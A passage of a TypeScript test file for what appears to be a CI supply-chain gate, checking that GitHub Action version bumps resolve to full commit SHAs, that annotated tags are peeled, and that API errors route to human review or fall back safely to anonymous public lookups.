          files: [{ filename: "dist/a.js", status: "modified", additions: 3, deletions: 1, changes: 4 }],
        };
      },
    };
    const countOutcome = await verifyActionBump({ name: "actions/checkout", from: SHA_A, to: SHA_B }, countMismatchFetcher);
    expect(countOutcome.ok).toBe(false);
  });

  test("verifyActionBump resolves exact refs, peels annotated tags, and compares only full SHAs", async () => {
    const seenRefs: string[] = [];
    const seenCompareArgs: Array<[string, string]> = [];
    const fetcher: ActionFetcher = {
      async getCommitSha(_repo, sha) {
        return sha;
      },
      async getDefaultBranch() {
        return "main";
      },
      async getReleaseTags() {
        return ["v4.2.2"];
      },
      async resolveRefCommitSha(_repo, ref) {
        seenRefs.push(ref);
        return ref === "refs/tags/v4.2.2" ? SHA_C : SHA_D;
      },
      async compareMeta(_repo, base, head) {
        seenCompareArgs.push([base, head]);
        if (base === SHA_B && head === SHA_D) {
          return { status: "diverged", totalCommits: 1, fileCount: 0, truncated: false, files: [] };
        }
        return {
          status: "ahead",
          totalCommits: 1,
          fileCount: 1,
          truncated: false,
          files: [{ filename: "dist/index.js", status: "modified", additions: 1, deletions: 1, changes: 2 }],
        };
      },
      async compareDiff() {
        return fileDiff("dist/index.js", ["const x = 1;"], ["const x = 2;"]);
      },
    };
    const outcome = await verifyActionBump({ name: "actions/checkout", from: SHA_A, to: SHA_B, toLabel: "v4.2.2" }, fetcher);
    expect(outcome.ok).toBe(true);
    expect(seenRefs).toEqual(["refs/heads/main", "refs/tags/v4.2.2"]);
    for (const [base, head] of seenCompareArgs) {
      expect(base).toMatch(/^[0-9a-f]{40}$/);
      expect(head).toMatch(/^[0-9a-f]{40}$/);
    }

    // createGhActionFetcher peels annotated tags via git/tags/<sha> and rejects prefix-match arrays.
    const tagObjectSha = "4444444444444444444444444444444444444444";
    const ghFetcher = createGhActionFetcher({
      execGh: async (args) => {
        const endpoint = args[args.length - 1] ?? "";
        if (endpoint === "repos/actions/checkout/git/ref/tags/v4.2.2") {
          return { stdout: JSON.stringify({ ref: "refs/tags/v4.2.2", object: { type: "tag", sha: tagObjectSha } }) };
        }
        if (endpoint === `repos/actions/checkout/git/tags/${tagObjectSha}`) {
          return { stdout: JSON.stringify({ sha: tagObjectSha, object: { type: "commit", sha: SHA_B } }) };
        }
        if (endpoint === "repos/actions/checkout/git/ref/tags/v4") {
          // GitHub returns an array on prefix match when the exact ref doesn't exist.
          return { stdout: JSON.stringify([{ ref: "refs/tags/v4.2.2", object: { type: "commit", sha: SHA_B } }]) };
        }
        throw new Error("HTTP 404 Not Found");
      },
      publicFetch: null,
    });
    expect(await ghFetcher.resolveRefCommitSha("actions/checkout", "refs/tags/v4.2.2")).toBe(SHA_B);
    expect(await ghFetcher.resolveRefCommitSha("actions/checkout", "refs/tags/v4")).toBeNull();
  });

  test("GitHub API unauthorized/error routes to human-review; safe anonymous public fallback on 403", async () => {
    const wf = (sha: string, tag: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${sha} # ${tag}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [wf(SHA_A, "v4.2.1"), wf(SHA_B, "v4.2.2")],
    });
    const failingFetcher: ActionFetcher = {
      async getCommitSha() {
        throw new Error("HTTP 403: Resource not accessible by integration");
      },
      async getDefaultBranch() {
        return null;
      },
      async getReleaseTags() {
        return [];
      },
      async resolveRefCommitSha() {
        return null;
      },
      async compareMeta() {
        return null;
      },
      async compareDiff() {
        return null;
      },
    };
    const report = await runGate({ diffs: [diff], blobs, actionFetcher: failingFetcher, runner: clearRunner(), mode: "test" });
    expect(report.decision).toBe("human-review");
    expect(report.reasons).toContain("deterministic:review:SC020");

    // On HTTP 403 cross-repo token denial, createGhActionFetcher falls back to anonymous public api.github.com.
    let anonUrls: string[] = [];
    const fallbackFetcher = createGhActionFetcher({
      env: {},
      execGh: async () => {
        const err = new Error("gh: Resource not accessible by integration (HTTP 403)") as Error & { stderr?: string };
        err.stderr = "gh: Resource not accessible by integration (HTTP 403)";
        throw err;
      },
      publicFetch: (async (input: string | URL | Request) => {
        const url = String(input);
        anonUrls.push(url);
        if (url === `https://api.github.com/repos/actions/checkout/commits/${SHA_B}`) {
          return new Response(JSON.stringify({ sha: SHA_B }), { status: 200 });
        }
        return new Response("Not Found", { status: 404 });
      }) as typeof fetch,
    });
    expect(await fallbackFetcher.getCommitSha("actions/checkout", SHA_B)).toBe(SHA_B);
    expect(anonUrls).toEqual([`https://api.github.com/repos/actions/checkout/commits/${SHA_B}`]);
    // When anonymous fallback also fails (e.g. private repo 404), it returns null (fail closed).
    expect(await fallbackFetcher.getCommitSha("org/private-action", SHA_B)).toBeNull();
  });
});
